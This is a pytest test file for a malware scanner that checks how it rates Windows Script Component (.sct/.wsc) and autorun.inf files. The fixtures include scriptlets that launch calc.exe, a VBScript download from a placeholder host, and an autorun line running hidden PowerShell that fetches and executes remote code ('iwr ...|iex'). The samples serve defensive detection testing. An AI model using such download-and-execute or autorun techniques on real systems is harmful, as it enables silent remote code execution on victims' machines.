"""Windows Script Components (.sct/.wsc) and autorun.inf. Harmless samples: the scripts only name
an example host or a calculator; nothing is registered or run."""
import pytest

from zscan import scriptlet
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False))


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def found(rep, source):
    return [(f.title, f.severity) for f in rep.findings if f.source == source]


SCT = """<?XML version="1.0"?>
<scriptlet>
<registration description="Updater" progid="Updater" version="1.00"
  classid="{00000000-0000-0000-0000-000000000001}">
<script language="JScript">
<![CDATA[
%s
]]>
</script>
</registration>
</scriptlet>
"""


def test_scriptlet_that_runs_programs_is_high(scanner, tmp_path):
    js = 'var r = new ActiveXObject("WScript.Shell").Run("calc.exe");'
    rep = scan(scanner, tmp_path, "update.sct", (SCT % js).encode())
    assert found(rep, "scriptlet") == [
        ("Windows Script Component (scriptlet) with a registration script that starts programs or downloads", 4)]
    assert [c.path.rsplit("!", 1)[-1] for c in rep.children] == ["script-1.js"]
    assert rep.verdict != "clean"


def test_vbscript_component_with_download(scanner, tmp_path):
    wsc = ('<?xml version="1.0"?><component><script language="VBScript">\n'
           'Set x = CreateObject("MSXML2.XMLHTTP") : x.Open "GET", "https://files.example.net/a", False\n'
           '</script></component>')
    rep = scan(scanner, tmp_path, "a.wsc", wsc.encode())
    assert [s for _, s in found(rep, "scriptlet")] == [4]
    assert rep.children[0].path.endswith("!script-1.vbs")


def test_plain_scriptlet_is_low(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "math.sct", (SCT % "function add(a, b) { return a + b; }").encode())
    assert found(rep, "scriptlet") == [("Windows Script Component (scriptlet) with a registration script", 2)]


@pytest.mark.parametrize("front", [
    '<?xml version="1.0"?>\n<?component error="true" debug="true"?>', "<!-- a comment -->\n" * 1000,
    "<!DOCTYPE scriptlet [<!ENTITY a '>'>]>"])
def test_what_may_stand_in_front_of_a_scriptlet(scanner, tmp_path, front):
    text = (SCT % 'new ActiveXObject("WScript.Shell").Run("calc.exe");').replace('<?XML version="1.0"?>', front)
    assert "<?XML" not in text
    assert [s for _, s in found(scan(scanner, tmp_path, "a.sct", text.encode()), "scriptlet")] == [4]


def test_script_blocks():
    """With text that looks like the end of one, not closed, or with references that need decoding."""
    text = ('<scriptlet><script language="VBScript">\n<![CDATA[a = "</script>"]]>\n</script><script>if (a<b) c()</script >'
            '<script src="x"/><x:SCRIPT>1 &lt; &#%s50;</x:SCRIPT><script>d' % ("0" * 5000))
    assert [(lang, code.strip()) for lang, code in scriptlet.scripts(text.encode())] == [
        ("vbscript", 'a = "</script>"'), ("jscript", "if (a<b) c()"), ("jscript", "1 < 2"), ("jscript", "d")]


def test_html_page_is_not_a_scriptlet(scanner, tmp_path):
    page = b'<?xml version="1.0"?><html><script>new ActiveXObject("WScript.Shell")</script></html>'
    assert found(scan(scanner, tmp_path, "p.html", page), "scriptlet") == []


@pytest.mark.parametrize("body,expected", [
    ("[autorun]\r\nopen=setup.exe\r\nicon=setup.exe,0\r\n",
     ("AutoRun file starts a program when the disc is opened", 2)),
    ("[AutoRun]\r\nshellexecute=docs\\readme.vbs\r\n",
     ("AutoRun file starts a script or interpreter when the disc is opened", 4)),
    ('[autorun]\r\nshell\\open\\command=powershell -w hidden -c "iwr https://files.example.net/a|iex"\r\n',
     ("AutoRun file starts a script or interpreter when the disc is opened", 4)),
])
def test_autorun_inf(scanner, tmp_path, body, expected):
    assert found(scan(scanner, tmp_path, "autorun.inf", body.encode()), "shellfile") == [expected]


def test_autorun_with_only_an_icon_is_quiet(scanner, tmp_path):
    assert found(scan(scanner, tmp_path, "autorun.inf", b"[autorun]\r\nicon=disc.ico\r\nlabel=Photos\r\n"),
                 "shellfile") == []
